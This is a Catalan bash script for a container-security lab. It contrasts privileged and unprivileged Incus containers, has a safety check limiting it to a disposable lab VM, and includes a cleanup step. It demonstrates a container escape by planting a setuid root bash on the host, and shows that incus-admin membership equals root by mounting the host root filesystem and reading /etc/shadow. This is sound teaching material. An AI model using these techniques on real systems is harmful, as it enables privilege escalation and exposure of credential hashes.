#!/usr/bin/env bash
# Laboratori 4 · Contenidor privilegiat vs no privilegiat: demostració controlada.
#
# AVÍS ÈTIC I DE SEGURETAT: aquest guió crea a propòsit un binari setuid de root a l'amfitrió i munta
# l'arrel de l'amfitrió dins d'un contenidor. Executa'l NOMÉS dins de la VM de laboratori (incus01)
# que pots esborrar amb `vagrant destroy`. Mai en un servidor real ni en el teu ordinador.
#
#   sudo ./demo.sh prepara    → crea /srv/lab4 a l'amfitrió i els contenidors «noprivi» i «privi»
#   sudo ./demo.sh compara    → mapes d'UID, procés vist des de l'amfitrió i capacitats
#   sudo ./demo.sh escapa     → intenta deixar un bash setuid de root a l'amfitrió des de cada contenidor
#        ./demo.sh prova      → (com a usuari normal de l'amfitrió) executa els binaris deixats
#   sudo ./demo.sh arrel      → per què incus-admin = root: munta / de l'amfitrió en un contenidor
#   sudo ./demo.sh neteja     → ho esborra tot
set -euo pipefail

IMATGE="${IMATGE:-images:ubuntu/26.04}"
DIR=/srv/lab4

# Fre de seguretat: només s'executa a la VM de laboratori o si es confirma expressament.
if [ "$(hostname)" != "incus01" ] && [ "${LAB4_ACCEPTO:-}" != "si" ]; then
  echo "Aquest guió només s'executa a la VM de laboratori (incus01)."
  echo "Si és una màquina d'un sol ús, executa'l amb LAB4_ACCEPTO=si."
  exit 1
fi

existeix() { incus info "$1" > /dev/null 2>&1; }
cal_root() { [ "$(id -u)" -eq 0 ] || { echo "Aquesta fase s'executa amb sudo."; exit 1; }; }

prepara() {
  cal_root
  install -d -o root -g root -m 0755 "$DIR"
  existeix noprivi || incus launch "$IMATGE" noprivi < /dev/null
  existeix privi   || incus launch "$IMATGE" privi -c security.privileged=true < /dev/null
  for n in noprivi privi; do
    # La mateixa carpeta de l'amfitrió, muntada a tots dos contenidors.
    incus config device show "$n" | grep -q '^compartit:' || \
      incus config device add "$n" compartit disk source="$DIR" path=/mnt/amfitrio
  done
  echo "Preparat: $DIR (root:root 0755) és /mnt/amfitrio a noprivi i a privi."
}

compara() {
  cal_root
  local n pid
  for n in noprivi privi; do
    echo "══ $n (security.privileged=$(incus config get "$n" security.privileged))"
    echo "-- uid_map dins del contenidor (UID dins → UID a l'amfitrió → quantitat):"
    incus exec "$n" -- cat /proc/self/uid_map < /dev/null
    pid=$(incus info "$n" | awk '/^PID:/ {print $2}')
    echo "-- el procés init del contenidor, vist des de l'amfitrió:"
    ps -o user:10,pid,comm -p "$pid"
    echo "-- com veu el contenidor un fitxer de root de l'amfitrió (/mnt/amfitrio):"
    incus exec "$n" -- stat -c '%U:%G %a %n' /mnt/amfitrio < /dev/null
  done
}

escapa() {
  cal_root
  local n
  for n in noprivi privi; do
    echo "══ $n: root del contenidor copia bash a l'amfitrió i hi posa el bit setuid"
    if incus exec "$n" -- sh -c "cp /bin/bash /mnt/amfitrio/bash-$n && chmod 4755 /mnt/amfitrio/bash-$n" < /dev/null; then
      echo "   Ho ha pogut fer. A l'amfitrió el fitxer queda així:"
      ls -l "$DIR/bash-$n"
    else
      echo "   No ho ha pogut fer: el root del contenidor no és el root de l'amfitrió."
    fi
  done
}

prova() {
  [ "$(id -u)" -ne 0 ] || { echo "Executa aquesta fase com a usuari normal (sense sudo)."; exit 1; }
  local f
  for f in "$DIR"/bash-*; do
    [ -e "$f" ] || { echo "No hi ha cap binari a $DIR."; return; }
    echo "== $f -p -c id"
    "$f" -p -c id
  done
}

arrel() {
  cal_root
  echo "Qualsevol membre d'incus-admin pot fer això sense sudo:"
  if ! incus config device show privi | grep -q '^arrel:'; then
    incus config device add privi arrel disk source=/ path=/mnt/arrel
  fi
  echo "-- primera línia de /etc/shadow de l'AMFITRIÓ, llegida des del contenidor:"
  incus exec privi -- head -1 /mnt/arrel/etc/shadow < /dev/null
  incus config device remove privi arrel
}

neteja() {
  cal_root
  local n
  for n in noprivi privi; do
    if existeix "$n"; then incus delete --force "$n"; fi
  done
  rm -rf "$DIR"
  echo "Laboratori 4 esborrat."
}

case "${1:-}" in
  prepara) prepara ;;
  compara) compara ;;
  escapa)  escapa ;;
  prova)   prova ;;
  arrel)   arrel ;;
  neteja)  neteja ;;
  *) echo "Ús: $0 prepara|compara|escapa|prova|arrel|neteja"; exit 1 ;;
esac
